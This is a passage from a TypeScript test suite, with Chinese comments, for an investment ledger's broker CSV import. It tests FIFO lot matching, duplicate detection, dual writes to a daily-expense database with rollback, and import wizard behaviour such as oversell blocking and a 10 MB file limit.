      expect(allEvents).toHaveLength(5);

      const replay = replayLedger(existingAccounts, allEvents);
      expect(replay.valid).toBe(true);
      expect(replay.issues).toEqual([]);

      // 驗證 2330 已實現損益：賣出毛額 140*700=98000，扣手續費100與稅200 -> 淨額 97700；成本 100*500 + 40*600 = 74000 -> 已實現損益 23700
      const realized2330 = replay.realizedTrades.find((t) => t.symbol === '2330');
      expect(realized2330).toBeDefined();
      expect(realized2330?.allocationMode).toBe('fifo');
      expect(realized2330?.allocations).toEqual([
        { buyEventId: buyId1, quantity: 100 },
        { buyEventId: buyId2, quantity: 40 },
      ]);
      expect(realized2330?.costBasis).toBeCloseTo(74000, 6);
      expect(realized2330?.realizedPnl).toBeCloseTo(23700, 6);

      // 驗證 0050 剩餘持倉 40 股，與寫入的 buyEventId 正確關聯
      const buy0050 = allEvents.find((ev) => ev.type === 'buy' && ev.symbol === '0050');
      const sell0050 = allEvents.find((ev) => ev.type === 'sell' && ev.symbol === '0050');
      expect(buy0050?.id).toBeDefined();
      expect(sell0050?.allocationMode).toBe('fifo');
      expect(sell0050?.lotAllocations).toEqual([
        { buyEventId: buy0050!.id!, quantity: 60 },
      ]);

      const holding0050 = replay.holdings.find((h) => h.symbol === '0050');
      expect(holding0050?.totalQuantity).toBeCloseTo(40, 6);
    });

    it('重複偵測應能區分同日同金額之 dividend 與 securities_lending、以及 market 與 ipo，不誤判重複', async () => {
      const existingEvents = [
        {
          id: 101,
          accountId: 1,
          date: '2026-03-10',
          type: 'buy',
          tradeKind: 'market',
          currency: 'TWD',
          symbol: '9901',
          assetName: '測試新股',
          assetType: 'tw_stock',
          quantity: 1000,
          unitPrice: 20,
          fee: 0,
          feeCurrency: 'TWD',
          tax: 0,
          createdAt: 1700000100000,
          updatedAt: 1700000100000,
        },
        {
          id: 102,
          accountId: 1,
          date: '2026-03-15',
          type: 'dividend',
          incomeCategory: 'dividend',
          currency: 'TWD',
          symbol: '9902',
          assetName: '測試ETF',
          amount: 500,
          fee: 0,
          feeCurrency: 'TWD',
          createdAt: 1700000200000,
          updatedAt: 1700000200000,
        },
      ] as InvestmentEvent[];

      const csv = [
        'date,type,currency,amount,symbol,assetName,assetType,quantity,unitPrice,fee,feeCurrency,tax,note',
        // 第 0 列：同日同金額同標的但為 ipo（相較既有 market 買入）-> 不可誤判重複
        '2026-03-10,ipo,TWD,,9901,測試新股,tw_stock,1000,20,0,TWD,0,IPO申購',
        // 第 1 列：同日同金額同標的但為 securities_lending（相較既有 dividend）-> 不可誤判重複
        '2026-03-15,securities_lending,TWD,500,9902,測試ETF,,,,0,TWD,,借券費收入',
        // 第 2 列：完全相同之一般 dividend（對照驗證：真的重複才應標記 isDuplicate: true）
        '2026-03-15,dividend,TWD,500,9902,測試ETF,,,,0,TWD,,重複配息',
      ].join('\n');

      const preview = await previewBrokerImport({
        pluginId: 'sand_dollar_csv',
        rawData: csv,
        accountId: 1,
        existingAccounts: [baseAccount],
        existingEvents,
      });

      expect(preview.valid).toBe(true);
      expect(preview.rows).toHaveLength(3);

      expect(preview.rows[0].isDuplicate).toBe(false);
      expect(preview.rows[0].included).toBe(true);

      expect(preview.rows[1].isDuplicate).toBe(false);
      expect(preview.rows[1].included).toBe(true);

      expect(preview.rows[2].isDuplicate).toBe(true);
      expect(preview.rows[2].included).toBe(false);

      expect(preview.eventsToCommit).toHaveLength(2);
    });

    it('withdraw 搭配 dailySyncType=expense 時，缺分類或支付方式應阻擋預覽；補齊後原子雙寫投資事件與日常消費支出（無 TransactionInactiveError 且 items[0].id 不撞碼）', async () => {
      const isolatedDailyDb = new TrackerDatabase(`TestImportDailySyncDB_${Date.now()}`);
      try {
        const accountId = await addInvestmentAccount(
          {
            name: '測試證券帳戶',
            initialCapitalTwd: 200000,
            initialCapitalDate: '2026-01-01',
            createdAt: 1700000000000,
            updatedAt: 1700000000000,
          },
          testDb,
        );
        // 預先換匯取得 500 USD 供外幣出金重放檢核
        await addInvestmentEvent(
          {
            accountId,
            date: '2026-01-02',
            type: 'fx_exchange',
            currency: 'USD',
            fromCurrency: 'TWD',
            fromAmount: 16000,
            toCurrency: 'USD',
            toAmount: 500,
            createdAt: 1700000010000,
            updatedAt: 1700000010000,
          },
          testDb,
        );

        const existingAccounts = await testDb.accounts.toArray();
        const existingEvents = await getInvestmentEvents(testDb);

        const csv = [
          'date,type,currency,amount,twdEquivalent,dailySyncType,dailyCategory,dailyPaymentMethod,dailyMerchant,note',
          '2026-03-05,withdraw,TWD,1200,,expense,,,,測試消費第一筆',
          '2026-03-06,withdraw,USD,100,3200,expense,餐飲,測試電支,行動支付消費,測試消費第二筆',
        ].join('\n');

        // 1. 缺分類時應標記 valid: false 阻擋寫入
        const previewMissingCat = await previewBrokerImport({
          pluginId: 'sand_dollar_csv',
          rawData: csv,
          accountId,
          existingAccounts,
          existingEvents,
          dailySyncDefaults: {
            category: '',
            paymentMethod: '測試電支',
            merchant: '測試消費',
          },
        } as Parameters<typeof previewBrokerImport>[0]);
        expect(previewMissingCat.valid).toBe(false);

        // 2. 缺支付方式時應標記 valid: false 阻擋寫入
        const previewMissingPm = await previewBrokerImport({
          pluginId: 'sand_dollar_csv',
          rawData: csv,
          accountId,
          existingAccounts,
          existingEvents,
          dailySyncDefaults: {
            category: '餐飲',
            paymentMethod: '',
            merchant: '測試消費',
          },
        } as Parameters<typeof previewBrokerImport>[0]);
        expect(previewMissingPm.valid).toBe(false);

        // 3. 補齊 dailySyncDefaults 後應通過預覽並可雙寫
        const previewValid = await previewBrokerImport({
          pluginId: 'sand_dollar_csv',
          rawData: csv,
          accountId,
          existingAccounts,
          existingEvents,
          dailySyncDefaults: {
            category: '餐飲',
            paymentMethod: '測試電支',
            merchant: '測試消費',
          },
        } as Parameters<typeof previewBrokerImport>[0]);
        expect(previewValid.valid).toBe(true);

        const commitRes = await commitBrokerImport({
          accountId,
          previewResult: previewValid,
          dbInstance: testDb,
          dailyDb: isolatedDailyDb,
        } as Parameters<typeof commitBrokerImport>[0]);

        expect(commitRes.success).toBe(true);
        expect(commitRes.importedCount).toBe(2);

        const allEvents = await getInvestmentEvents(testDb);
        const withdrawEvents = allEvents.filter((e) => e.type === 'withdraw');
        expect(withdrawEvents).toHaveLength(2);
        withdrawEvents.forEach((ev) => {
          expect(ev.syncedDailyType).toBe('expense');
          expect(typeof ev.syncedDailyRecordId).toBe('number');
          expect(ev.syncedDailyRecordId).toBeGreaterThan(0);
        });

        const expenses = await isolatedDailyDb.expenses.toArray();
        expect(expenses).toHaveLength(2);
        const itemIds = expenses.map((e) => e.items[0]?.id);
        expect(new Set(itemIds).size).toBe(2);

        const twdExpense = expenses.find((e) => e.totalAmount === 1200);
        expect(twdExpense).toBeDefined();
        expect(twdExpense!.items[0].category).toBe('餐飲');
        expect(twdExpense!.paymentMethod).toBe('測試電支');
        expect(twdExpense!.merchant).toBe('測試消費');

        const usdExpense = expenses.find((e) => e.totalAmount === 3200);
        expect(usdExpense).toBeDefined();
        expect(usdExpense!.isForeign).toBe(true);
        expect(usdExpense!.currency).toBe('USD');
        expect(usdExpense!.foreignAmount).toBe(100);
        expect(usdExpense!.merchant).toBe('行動支付消費');
      } finally {
        await isolatedDailyDb.delete();
      }
    });

    it('批次匯入含同步日常消費出金列時，若投資資料庫寫入失敗應補償清理已寫入的日常消費紀錄（不留孤兒支出）', async () => {
      const isolatedDailyDb = new TrackerDatabase(`TestImportCompensationDB_${Date.now()}`);
      try {
        const accountId = await addInvestmentAccount(
          {
            name: '測試補償帳戶',
            initialCapitalTwd: 200000,
            initialCapitalDate: '2026-01-01',
            createdAt: 1700000000000,
            updatedAt: 1700000000000,
          },
          testDb,
        );
        const existingAccounts = await testDb.accounts.toArray();

        // 先驗證正常匯入會確實寫入日常支出，避免因尚未實作雙寫而產生假通過
        const baselineCsv = [
          'date,type,currency,amount,dailySyncType,dailyCategory,dailyPaymentMethod,dailyMerchant,note',
          '2026-03-01,withdraw,TWD,500,expense,餐飲,測試電支,測試消費,基準同步出金',
        ].join('\n');
        const baselinePreview = await previewBrokerImport({
          pluginId: 'sand_dollar_csv',
          rawData: baselineCsv,
          accountId,
          existingAccounts,
          existingEvents: [],
        });
        expect(baselinePreview.valid).toBe(true);

        const baselineCommit = await commitBrokerImport({
          accountId,
          previewResult: baselinePreview,
          dbInstance: testDb,
          dailyDb: isolatedDailyDb,
        } as Parameters<typeof commitBrokerImport>[0]);
        expect(baselineCommit.success).toBe(true);
        expect(await isolatedDailyDb.expenses.toArray()).toHaveLength(1);

        // 再進行含同步出金與第 2 筆異常失敗之批次匯入
        const afterBaselineEvents = await getInvestmentEvents(testDb);
        const failCsv = [
          'date,type,currency,amount,dailySyncType,dailyCategory,dailyPaymentMethod,dailyMerchant,note',
          '2026-03-05,withdraw,TWD,1000,expense,餐飲,測試電支,測試消費,第一筆同步出金',
          '2026-03-06,deposit,TWD,5000,,,,,第二筆入金觸發失敗',
        ].join('\n');

        const failPreview = await previewBrokerImport({
          pluginId: 'sand_dollar_csv',
          rawData: failCsv,
          accountId,
          existingAccounts,
          existingEvents: afterBaselineEvents,
        });
        expect(failPreview.valid).toBe(true);

        // 模擬投資庫寫入第 2 筆事件時發生非預期寫入異常，觸發交易回滾與日常端補償刪除
        const originalAdd = testDb.events.add.bind(testDb.events);
        let callCount = 0;
        vi.spyOn(testDb.events, 'add').mockImplementation(async (item, key) => {
          callCount += 1;
          if (callCount >= 2) {
            throw new Error('模擬投資資料庫寫入失敗');
          }
          return originalAdd(item, key);
        });

        const commitRes = await commitBrokerImport({
          accountId,
          previewResult: failPreview,
          dbInstance: testDb,
          dailyDb: isolatedDailyDb,
        } as Parameters<typeof commitBrokerImport>[0]);

        expect(commitRes.success).toBe(false);
        // 投資庫維持僅有基準 1 筆事件，日常庫維持僅有基準 1 筆支出（絕不留孤兒支出）
        expect(await getInvestmentEvents(testDb)).toHaveLength(1);
        expect(await isolatedDailyDb.expenses.toArray()).toHaveLength(1);
      } finally {
        await isolatedDailyDb.delete();
      }
    });
  });

  // ============================================================================
  // 4. 匯入精靈互動元件（InvestmentImportWizardModal.vue）
  // ============================================================================
  describe('4. 匯入精靈元件互動驗證 (InvestmentImportWizardModal.vue)', () => {
    it('完成 3 步驟後若買入超過可用餘額應允許寫入並保留負現金；若賣出超賣 (OVERSOLD_LOT) 則顯示超賣警示且寫入按鈕為 disabled', async () => {
      const accountId = await addInvestmentAccount(
        {
          name: '小資帳戶',
          initialCapitalTwd: 10000,
          initialCapitalDate: '2026-01-01',
          createdAt: Date.now(),
          updatedAt: Date.now(),
        },
        investmentDb,
      );
      const accounts = await investmentDb.accounts.toArray();

      // 子情境 1：買入金額 50,000 超過可用 10,000 -> 允許預覽與寫入，重放餘額 -40,000
      const mountBuy = mountWizardModal({ accounts });
      activeCleanups.push(mountBuy.cleanup);
      await flushAsync();

      const fileInputBuy = await advanceWizardToUploadStep(mountBuy.container, accountId);

      const csvText = [
        'date,type,currency,symbol,assetName,assetType,quantity,unitPrice,fee,feeCurrency,tax,note',
        '2026-02-01,buy,TWD,2330,台積電,tw_stock,100,500,0,TWD,0,負現金買單',
      ].join('\n');
      dispatchFileUpload(fileInputBuy, new File([csvText], 'overspend.csv', { type: 'text/csv' }));
      await flushAsync(100);

      const commitBtnBuy =
        findButton(mountBuy.container, '確認匯入', '[data-testid="btn-commit-import"]') ??
        findButton(mountBuy.container, '開始匯入') ??
        findButton(mountBuy.container, '寫入');
      expect(commitBtnBuy, '預覽階段應呈現確認寫入按鈕').not.toBeNull();
      expect(commitBtnBuy!.disabled, '負現金買入預覽時寫入按鈕不應被鎖定').toBe(false);

      commitBtnBuy!.click();
      await flushAsync(100);

      const eventsAfterBuy = await getInvestmentEvents(investmentDb);
      expect(eventsAfterBuy).toHaveLength(1);
      const replayBuy = replayLedger(accounts, eventsAfterBuy);
      expect(replayBuy.accountStates[accountId].cashPools.TWD.balance).toBe(-40000);

      // 子情境 2：賣出超過可用庫存（200 股 > 已持有 100 股）-> 顯示超賣警示且寫入按鈕為 disabled
      const mountOversell = mountWizardModal({ accounts });
      activeCleanups.push(mountOversell.cleanup);
      await flushAsync();

      const fileInputSell = await advanceWizardToUploadStep(mountOversell.container, accountId);
      const oversellCsvText = [
        'date,type,currency,symbol,assetName,assetType,quantity,unitPrice,fee,feeCurrency,tax,note',
        '2026-02-05,sell,TWD,2330,台積電,tw_stock,200,550,0,TWD,0,超賣賣單',
      ].join('\n');
      dispatchFileUpload(fileInputSell, new File([oversellCsvText], 'oversell.csv', { type: 'text/csv' }));
      await flushAsync(100);

      expect(mountOversell.container.textContent).toMatch(/超賣|OVERSOLD_LOT|庫存|不足/);

      const commitBtnSell =
        findButton(mountOversell.container, '確認匯入', '[data-testid="btn-commit-import"]') ??
        findButton(mountOversell.container, '開始匯入') ??
        findButton(mountOversell.container, '寫入');
      expect(commitBtnSell, '預覽階段應呈現確認寫入按鈕').not.toBeNull();
      expect(commitBtnSell!.disabled, '超賣紅燈時寫入按鈕必須為 disabled').toBe(true);

      // 確認未寫入超賣事件
      expect(await getInvestmentEvents(investmentDb)).toHaveLength(1);
    });

    it('應支援切換強匯重複列、成功寫入後顯示完成摘要並觸發 imported 事件', async () => {
      const accountId = await addInvestmentAccount(
        {
          name: '台股主力戶',
          initialCapitalTwd: 500000,
          initialCapitalDate: '2026-01-01',
          createdAt: Date.now(),
          updatedAt: Date.now(),
        },
        investmentDb,
      );

      // 既有買進事件
      await addInvestmentEvent(
        {
          accountId,
          date: '2026-01-10',
          type: 'buy',
          currency: 'TWD',
          symbol: '0050',
          assetName: '元大台灣50',
          assetType: 'tw_etf',
          quantity: 100,
          unitPrice: 180,
          fee: 0,
          tax: 0,
          createdAt: Date.now(),
          updatedAt: Date.now(),
        },
        investmentDb,
      );

      const accounts = await investmentDb.accounts.toArray();
      const { container, emitted, cleanup } = mountWizardModal({ accounts });
      activeCleanups.push(cleanup);
      await flushAsync();

      const fileInput = await advanceWizardToUploadStep(container, accountId);

      // 1 筆重複列 + 1 筆新買進列
      const csvText = [
        'date,type,currency,symbol,assetName,assetType,quantity,unitPrice,fee,feeCurrency,tax,note',
        '2026-01-10,buy,TWD,0050,元大台灣50,tw_etf,100,180,0,TWD,0,疑似重複列',
        '2026-02-15,buy,TWD,2330,台積電,tw_stock,100,900,0,TWD,0,新買單',
      ].join('\n');
      const file = new File([csvText], 'trades.csv', { type: 'text/csv' });
      dispatchFileUpload(fileInput, file);
      await flushAsync(100);

      // 預覽應該偵測到疑似重複列並顯示切換強制匯入之核取方塊
      const duplicateCheckbox = (container.querySelector('[data-testid="toggle-force-duplicate-0"]') ||
        container.querySelector('input[type="checkbox"]')) as HTMLInputElement | null;
      expect(duplicateCheckbox, '存在疑似重複列時應提供切換強制匯入核取方塊').not.toBeNull();
      expect(duplicateCheckbox!.checked).toBe(false);

      // 勾選強制匯入該重複列
      duplicateCheckbox!.checked = true;
      duplicateCheckbox!.dispatchEvent(new Event('change', { bubbles: true }));
      await flushAsync(100);

      const commitBtn = findButton(container, '確認匯入', '[data-testid="btn-commit-import"]') ??
        findButton(container, '開始匯入') ??
        findButton(container, '寫入');
      expect(commitBtn).not.toBeNull();
      expect(commitBtn!.disabled).toBe(false);

      commitBtn!.click();
      await flushAsync(120);

      // 驗證資料庫已寫入這 2 筆（既有 1 筆 + 強匯 1 筆 + 新買 1 筆 = 3 筆）
      const finalEvents = await getInvestmentEvents(investmentDb);
      expect(finalEvents).toHaveLength(3);

      // 驗證顯示完成摘要並 emit imported
      expect(container.textContent).toMatch(/成功|完成|已匯入/);
      expect(emitted.imported.length).toBeGreaterThanOrEqual(1);
    });

    it('預覽步驟中包含賣出列時，預覽表格應於賣出列明確標註「FIFO 預設配對」提示文字或徽章', async () => {
      const accountId = await addInvestmentAccount(
        {
          name: 'FIFO 預覽測試戶',
          initialCapitalTwd: 500000,
          initialCapitalDate: '2026-01-01',
          createdAt: Date.now(),
          updatedAt: Date.now(),
        },
        investmentDb,
      );

      // 預先建立買進持倉，讓賣出列可以合法通過帳務檢核
      await addInvestmentEvent(
        {
          accountId,
          date: '2026-01-05',
          type: 'buy',
          currency: 'TWD',
          symbol: '2330',
          assetName: '台積電',
          assetType: 'tw_stock',
          quantity: 100,
          unitPrice: 900,
          fee: 0,
          tax: 0,
          createdAt: Date.now(),
          updatedAt: Date.now(),
        },
        investmentDb,
      );

      const accounts = await investmentDb.accounts.toArray();
      const { container, cleanup } = mountWizardModal({ accounts });
      activeCleanups.push(cleanup);
      await flushAsync();

      const fileInput = await advanceWizardToUploadStep(container, accountId);

      // 上傳同時包含買進列與賣出列的 CSV
      const csvText = [
        'date,type,currency,symbol,assetName,assetType,quantity,unitPrice,fee,feeCurrency,tax,note',
        '2026-02-01,buy,TWD,0050,元大台灣50,tw_etf,100,180,0,TWD,0,一般買進',
        '2026-02-10,sell,TWD,2330,台積電,tw_stock,40,1000,0,TWD,0,賣出測試',
      ].join('\n');
      const file = new File([csvText], 'sell-preview.csv', { type: 'text/csv' });
      dispatchFileUpload(fileInput, file);
      await flushAsync(100);

      // 預覽列表應呈現 2 筆交易列，且在賣出列明確標註「FIFO 預設配對」提示文字或徽章
      const previewItems = Array.from(container.querySelectorAll('ul li'));
      const buyRow = previewItems.find(
        (li) => li.textContent?.includes('0050') && li.textContent?.includes('買進'),
      );
      const sellRow = previewItems.find(
        (li) => li.textContent?.includes('2330') && li.textContent?.includes('賣出'),
      );

      expect(buyRow, '預覽表格應渲染買進列').toBeDefined();
      expect(sellRow, '預覽表格應渲染賣出列').toBeDefined();
      expect(sellRow!.textContent, '賣出列必須明確標註「FIFO 預設配對」提示文字或徽章').toContain(
        'FIFO 預設配對',
      );
      expect(buyRow!.textContent, '非賣出列不應標註「FIFO 預設配對」').not.toContain(
        'FIFO 預設配對',
      );
    });

    it('預覽步驟應正確顯示 IPO 申購、借券費、存款息標籤', async () => {
      const accountId = await addInvestmentAccount(
        {
          name: '測試預覽標籤帳戶',
          initialCapitalTwd: 500000,
          initialCapitalDate: '2026-01-01',
          createdAt: Date.now(),
          updatedAt: Date.now(),
        },
        investmentDb,
      );

      const accounts = await investmentDb.accounts.toArray();
      const { container, cleanup } = mountWizardModal({ accounts });
      activeCleanups.push(cleanup);
      await flushAsync();

      const fileInput = await advanceWizardToUploadStep(container, accountId);

      const csvText = [
        'date,type,currency,amount,symbol,assetName,assetType,quantity,unitPrice,fee,feeCurrency,tax,note',
        '2026-03-01,ipo,TWD,,9901,測試新股,tw_stock,1000,20,70,TWD,0,新股申購',
        '2026-03-05,securities_lending,TWD,500,9902,測試ETF,,,,0,TWD,,借券費入帳',
        '2026-03-10,interest,TWD,200,,,,,,0,TWD,,交割戶利息',
      ].join('\n');
      const file = new File([csvText], 'pr2-labels.csv', { type: 'text/csv' });
      dispatchFileUpload(fileInput, file);
      await flushAsync(100);

      const previewItems = Array.from(container.querySelectorAll('ul li'));
      const ipoRow = previewItems.find((li) => li.textContent?.includes('9901'));
      const lendingRow = previewItems.find((li) => li.textContent?.includes('9902'));
      const interestRow = previewItems.find(
        (li) => li.textContent?.includes('200') && !li.textContent?.includes('9901') && !li.textContent?.includes('9902'),
      );

      expect(ipoRow, '預覽應包含 IPO 申購列').toBeDefined();
      expect(ipoRow!.textContent).toContain('IPO 申購');

      expect(lendingRow, '預覽應包含借券費列').toBeDefined();
      expect(lendingRow!.textContent).toContain('借券費');

      expect(interestRow, '預覽應包含存款息列').toBeDefined();
      expect(interestRow!.textContent).toContain('存款息');
    });

    it('上傳含 dailySyncType=expense 之標準 CSV 時，應於預覽列顯示逐筆設定、無「請選擇...」、自動帶入 CSV dailyMerchant 並支援就地新增分類與支付方式後雙寫', async () => {
      await db.categories.bulkAdd([
        { name: '餐飲', type: 'expense', isDefault: true, isPreferred: false },
      ]);
      await db.paymentMethods.bulkAdd([
        { name: '測試電支', isDefault: false, isPreferred: false },
      ]);

      const accountId = await addInvestmentAccount(
        {
          name: '測試證券帳戶',
          initialCapitalTwd: 100000,
          initialCapitalDate: '2026-01-01',
          createdAt: Date.now(),
          updatedAt: Date.now(),
        },
        investmentDb,
      );

      const accounts = await investmentDb.accounts.toArray();
      const { container, cleanup } = mountWizardModal({ accounts });
      activeCleanups.push(cleanup);
      await flushAsync();

      const fileInput = await advanceWizardToUploadStep(container, accountId);

      // 兩筆出金：第一筆預先帶入 dailyMerchant「早餐店」，第二筆全部留空待逐筆就地新增
      const csvText = [
        'date,type,currency,amount,dailySyncType,dailyCategory,dailyPaymentMethod,dailyMerchant,note',
        '2026-03-10,withdraw,TWD,1500,expense,,,早餐店,測試消費同步1',
        '2026-03-11,withdraw,TWD,800,expense,,,,測試消費同步2',
      ].join('\n');
      dispatchFileUpload(
        fileInput,
        new File([csvText], 'withdraw-expense-sync.csv', { type: 'text/csv' }),
      );
      await flushAsync(140);

      // 不應存在上方批次設定區塊，且逐筆設定應獨立於預覽明細列表 (ul.divide-y) 之外
      expect(container.querySelector('[data-testid="batch-daily-sync-section"]')).toBeNull();
      const dailySyncPanel = container.querySelector('[data-testid="daily-sync-rows-panel"]');
      expect(dailySyncPanel, '應顯示獨立的逐筆日常同步設定區塊').not.toBeNull();
      expect(container.querySelector('ul.divide-y [data-testid="row-daily-sync-0"]')).toBeNull();

      // 獨立區塊內應顯示逐筆設定，且自動帶入第一筆的 dailyMerchant「早餐店」
      const row0Sync = dailySyncPanel!.querySelector('[data-testid="row-daily-sync-0"]');
      const row1Sync = dailySyncPanel!.querySelector('[data-testid="row-daily-sync-1"]');
      expect(row0Sync).not.toBeNull();
      expect(row1Sync).not.toBeNull();

      const row0Merchant = container.querySelector<HTMLInputElement>('[data-testid="row-daily-merchant-0"]');
      expect(row0Merchant?.value).toBe('早餐店');

      // 下拉選單不得出現「請選擇」佔位文字
      const row0CatSelect = container.querySelector<HTMLSelectElement>('[data-testid="row-daily-category-0"]')!;
      const row0PaySelect = container.querySelector<HTMLSelectElement>('[data-testid="row-daily-payment-method-0"]')!;
      expect(Array.from(row0CatSelect.options).some((opt) => opt.textContent?.includes('請選擇'))).toBe(false);
      expect(Array.from(row0PaySelect.options).some((opt) => opt.textContent?.includes('請選擇'))).toBe(false);

      const commitBtn =
        findButton(container, '確認匯入', '[data-testid="btn-commit-import"]') ??
        findButton(container, '開始匯入') ??
        findButton(container, '寫入');
      expect(commitBtn).not.toBeNull();
      expect(commitBtn!.disabled, '未完成所有同步列設定前，確認匯入必須為 disabled').toBe(true);

      // 測試「全不選」：全部取消同步至日常後應解除日常必填阻擋
      const deselectAllBtn = container.querySelector<HTMLButtonElement>('[data-testid="btn-daily-sync-deselect-all"]')!;
      deselectAllBtn.click();
      await flushAsync(100);
      expect(commitBtn!.disabled, '全不選（皆不同步至日常）後應允許只寫入投資帳本').toBe(false);
      expect(container.querySelector('[data-testid="row-daily-sync-0"]')?.textContent).toContain('不同步至日常');

      // 測試「全選」：恢復全部勾選同步
      const selectAllBtn = container.querySelector<HTMLButtonElement>('[data-testid="btn-daily-sync-select-all"]')!;
      selectAllBtn.click();
      await flushAsync(100);
      expect(commitBtn!.disabled, '全選恢復後未填必填項應再度阻擋').toBe(true);

      // 第一筆選既有分類「餐飲」與支付方式「測試電支」
      const row0CatAfter = container.querySelector<HTMLSelectElement>('[data-testid="row-daily-category-0"]')!;
      const row0PayAfter = container.querySelector<HTMLSelectElement>('[data-testid="row-daily-payment-method-0"]')!;
      row0CatAfter.value = '餐飲';
      row0CatAfter.dispatchEvent(new Event('change', { bubbles: true }));
      await flushAsync(60);
      row0PayAfter.value = '測試電支';
      row0PayAfter.dispatchEvent(new Event('change', { bubbles: true }));
      await flushAsync(80);

      // 第二筆先就地「+ 新增分類...」與「+ 新增支付方式...」，隨後再測試個別取消同步至日常
      const row1CatSelect = container.querySelector<HTMLSelectElement>('[data-testid="row-daily-category-1"]')!;
      row1CatSelect.value = '__add_new__';
      row1CatSelect.dispatchEvent(new Event('change', { bubbles: true }));
      await flushAsync(40);

      const addCatInput = container.querySelector<HTMLInputElement>('[data-testid="row-daily-add-input-1"]')!;
      addCatInput.value = '投資提領';
      addCatInput.dispatchEvent(new Event('input', { bubbles: true }));
      await flushAsync(20);
      container.querySelector<HTMLButtonElement>('[data-testid="row-daily-add-confirm-1"]')!.click();
      await flushAsync(100);

      const row1PaySelect = container.querySelector<HTMLSelectElement>('[data-testid="row-daily-payment-method-1"]')!;
      row1PaySelect.value = '__add_new__';
      row1PaySelect.dispatchEvent(new Event('change', { bubbles: true }));
      await flushAsync(40);

      const addPayInput = container.querySelector<HTMLInputElement>('[data-testid="row-daily-add-input-1"]')!;
      addPayInput.value = '新銀行帳戶';
      addPayInput.dispatchEvent(new Event('input', { bubbles: true }));
      await flushAsync(20);
      container.querySelector<HTMLButtonElement>('[data-testid="row-daily-add-confirm-1"]')!.click();
      await flushAsync(120);

      expect(commitBtn!.disabled, '兩筆皆完成逐筆設定後，確認匯入應轉為 enabled').toBe(false);

      // 個別取消第二筆同步至日常（僅第一筆雙寫日常，第二筆只寫入投資）
      const row1Toggle = container.querySelector<HTMLInputElement>('[data-testid="row-daily-sync-toggle-1"]')!;
      row1Toggle.checked = false;
      row1Toggle.dispatchEvent(new Event('change', { bubbles: true }));
      await flushAsync(100);
      expect(commitBtn!.disabled).toBe(false);

      commitBtn!.click();
      await flushAsync(140);

      const invEvents = await getInvestmentEvents(investmentDb);
      const expenses = await getExpenses();

      expect(invEvents).toHaveLength(2);
      expect(expenses).toHaveLength(1);
      expect(expenses[0].items[0].category).toBe('餐飲');
      expect(expenses[0].paymentMethod).toBe('測試電支');
      expect(expenses[0].merchant).toBe('早餐店');
      expect(invEvents[1].syncedDailyRecordId).toBeUndefined();
    });

    it('選擇超過 10 MB 之檔案時應顯示 10 MB 上限錯誤訊息且不呼叫 arrayBuffer() 或 text()', async () => {
      const accountId = await addInvestmentAccount(
        {
          name: '大檔測試帳戶',
          initialCapitalTwd: 100000,
          initialCapitalDate: '2026-01-01',
          createdAt: Date.now(),
          updatedAt: Date.now(),
        },
        investmentDb,
      );
      const accounts = await investmentDb.accounts.toArray();

      const { container, cleanup } = mountWizardModal({ accounts });
      activeCleanups.push(cleanup);
      await flushAsync();

      const fileInput = await advanceWizardToUploadStep(container, accountId);

      const oversizedFile = new File(['dummy'], 'oversized-import.csv', { type: 'text/csv' });
      Object.defineProperty(oversizedFile, 'size', { value: 11 * 1024 * 1024 });
      const arrayBufferSpy = vi.spyOn(oversizedFile, 'arrayBuffer');
      const textSpy = vi.spyOn(oversizedFile, 'text');

      dispatchFileUpload(fileInput, oversizedFile);
      await flushAsync(100);

      expect(container.textContent).toMatch(/10\s*MB/i);
      expect(arrayBufferSpy).not.toHaveBeenCalled();
      expect(textSpy).not.toHaveBeenCalled();
    });
  });

  // ============================================================================
  // 5. PR 5：國泰證券（台股歷史成交明細 CSV）外掛、管線與精靈互動擴充
  // ============================================================================
  describe('5. 國泰證券（台股歷史成交明細 CSV）匯入流程完整行為驗證', () => {
    const CATHAY_HEADER =
      '股名,日期,成交股數,淨收付金額,買賣別,成交價,成本,手續費,交易稅,稅款,融資金額,利息,借券費,委託書號,幣別';

    /** 輔助：使用 Vite import.meta.glob 安全取得國泰外掛（確保 Red 階段既有測試不因缺檔崩潰） */
    const pluginModuleLoaders = import.meta.glob<{
      cathaySecTwCsvPlugin?: {
        id: string;
        name: string;
        generateTemplateCsv: () => string;
        parse: (
          rawData: string | ArrayBuffer | Uint8Array,
          options?: { symbolByNameMap?: Map<string, string> },
        ) => {
          rows: Array<{
            rowIndex: number;
            lineNumber: number;
            rawRow: string[];
            event?: Record<string, unknown>;
            errors: string[];
          }>;
          errors: string[];
          warnings?: string[];
          unresolvedSymbols?: Array<{
            rawName: string;
            normalizedName: string;
            rowCount: number;
          }>;
        };
      };
    }>('@/investment/importers/plugins/*.ts');

    async function loadCathayPlugin() {
      const entry = Object.entries(pluginModuleLoaders).find(([path]) =>
        path.endsWith('/cathaySecTwCsvPlugin.ts'),
      );
      expect(entry, '必須存在 cathaySecTwCsvPlugin.ts 模組').toBeDefined();
      const mod = await entry![1]();
      expect(mod.cathaySecTwCsvPlugin, '必須匯出 cathaySecTwCsvPlugin').toBeDefined();
      return mod.cathaySecTwCsvPlugin!;
    }

    function getNormalizeAssetNameForLookup(): (name: string) => string {
      const fn = (importerUtils as Record<string, unknown>).normalizeAssetNameForLookup;
      expect(typeof fn, 'utils.ts 必須匯出 normalizeAssetNameForLookup').toBe('function');
      return fn as (name: string) => string;
    }

    /** 輔助：建立含響應式 isOpen 控制的精靈掛載器，供測試同一實例關閉與重開狀態清空 */
    function mountControllableWizardModal(props: Record<string, unknown> = {}) {
      const container = document.createElement('div');
      document.body.appendChild(container);
      const emitted = {
        close: [] as unknown[],
        imported: [] as unknown[],
      };
      const isOpenRef = ref(true);

      const Wrapper = defineComponent({
        setup() {
          return () =>
            h(InvestmentImportWizardModal, {
              isOpen: isOpenRef.value,
              ...props,
              onClose: () => {
                emitted.close.push(true);
                isOpenRef.value = false;
              },
              onImported: (payload: unknown) => {
                emitted.imported.push(payload);
              },
            });
        },
      });

      const app = createApp(Wrapper);
      const vm = app.mount(container);

      return {
        app,
        vm,
        container,
        emitted,
        setOpen: async (open: boolean) => {
          isOpenRef.value = open;
          await flushAsync(80);
        },
        cleanup: () => {
          app.unmount();
          container.remove();
        },
      };
    }

    describe('5.1 外掛註冊表與預設順序契約 (registry.ts)', () => {
      it('getBrokerImportPlugins() 應維持凍結陣列、第 0 筆為 sand_dollar_csv，並包含 cathay_sec_tw_csv', () => {
        const plugins = getBrokerImportPlugins();

        expect(Object.isFrozen(plugins)).toBe(true);
        expect(plugins[0]?.id).toBe('sand_dollar_csv');

